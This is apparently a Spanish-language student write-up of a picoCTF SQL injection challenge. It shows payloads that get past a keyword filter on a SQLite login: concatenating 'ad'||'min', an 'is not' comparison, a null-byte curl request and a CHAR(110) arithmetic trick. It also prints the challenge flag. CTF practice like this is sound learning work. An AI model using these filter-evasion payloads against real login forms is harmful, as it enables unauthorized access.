En la primera fase nos filtran
```
or and true false union like = > < ; -- /* */ admin
```

Probamos con mayusculas algo tipo
```
Admin; o ad'||'min
en la password -> (SELECT password FROM users WHERE username = 'ad'||'min')
```
pero nada. Ademas de los filtros hay un filtro por cantidad de caracteres en los inputs.

probe algo que quedo como

```
SELECT username, password FROM users WHERE username='' | ('a' is 'a' AND password='') | 'a' is 'a'
```
y parece que funciona pero no resuelve el lab, es decir, no me tira ningun error pero me dice que no soy admin.

Probando varias cosas termine viendo una resolucion, iba encaminado con el IS y el IS NOT
```
SELECT username, password FROM users WHERE username='ad'||'min' AND password='a' is not 'b'
```

esta es la query que lo resuelve (no entiendo por que funciona esto, como es que AND password='a' is not 'b' funciona)

```
picoCTF{0n3_m0r3_t1m3_85a265ac}
```


Vi en internet que esto funciona tambien
```
curl --data "user=ad'||'min'%00&pass=a" http://mercury.picoctf.net:35178/index.php --cookie "PHPSESSID=5ntoldq0gkiutgqkmkgfqbe5vb" --output -
```

donde ese %00 es un null byte, y esto supuestamente termina la query donde este ese null. Lo unico que no se interpreta desde la web por eso es por curl. La cookie es para que luego podamos ir a buscar la respuesta
```
1. `curl http://mercury.picoctf.net:35178/filter.php --cookie "PHPSESSID=5ntoldq0gkiutgqkmkgfqbe5vb" | grep picoCTF`
```

tambien vi esto muy bueno
```
With `admi'||CHAR(` as username and `-0+110)||'` as password, the query is transformed into `SELECT username, password FROM users WHERE username='admi'||CHAR(' AND password='-0+110)||''`

`' AND password='-0+110` is `110`, `CHAR(110)` is `'n'`, and `'admi'||'n'||''` is `'admin'`

The final query looks like: `SELECT username, password FROM users WHERE username='admin'`
```

esto funciona ya que en operaciones matematicas sqlite transforma lo que no sea numero a 0, entonces 
```
CHAR(' AND password='-0+110) -> CHAR(0-0+110) -> CHAR(110) -> n
```
